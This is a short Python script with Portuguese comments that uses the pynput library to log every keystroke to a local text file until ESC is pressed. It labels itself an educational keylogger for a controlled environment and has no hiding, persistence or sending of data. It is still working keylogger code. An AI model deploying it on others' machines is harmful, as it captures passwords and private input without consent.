from pynput import keyboard

ARQUIVO_LOG = "log_teclas.txt"


def ao_pressionar(tecla):
  try:
    with open(ARQUIVO_LOG, "a", encoding="utf-8") as log:
      # Se for um caractere normal (letra, número, símbolo)
      if hasattr(tecla, "char") and tecla.char is not None:
        log.write(tecla.char)
      elif tecla == keyboard.Key.space:
        log.write(" ")
      elif tecla == keyboard.Key.enter:
        log.write("\n")
      else:
        # Registra teclas especiais entre colchetes, ex: [Key.backspace]
        log.write(f" [{tecla.name}] ")
  except Exception as erro:
    print(f"Erro ao gravar tecla: {erro}")


def ao_soltar(tecla):
  # Pressione ESC para encerrar o teste com segurança
  if tecla == keyboard.Key.esc:
    print("\nTeste encerrado com a tecla ESC.")
    return False


print("Keylogger educacional iniciado em ambiente controlado.")
print("Digite algo para testar e pressione ESC para parar.")

with keyboard.Listener(on_press=ao_pressionar, on_release=ao_soltar) as listener:
  listener.join()
  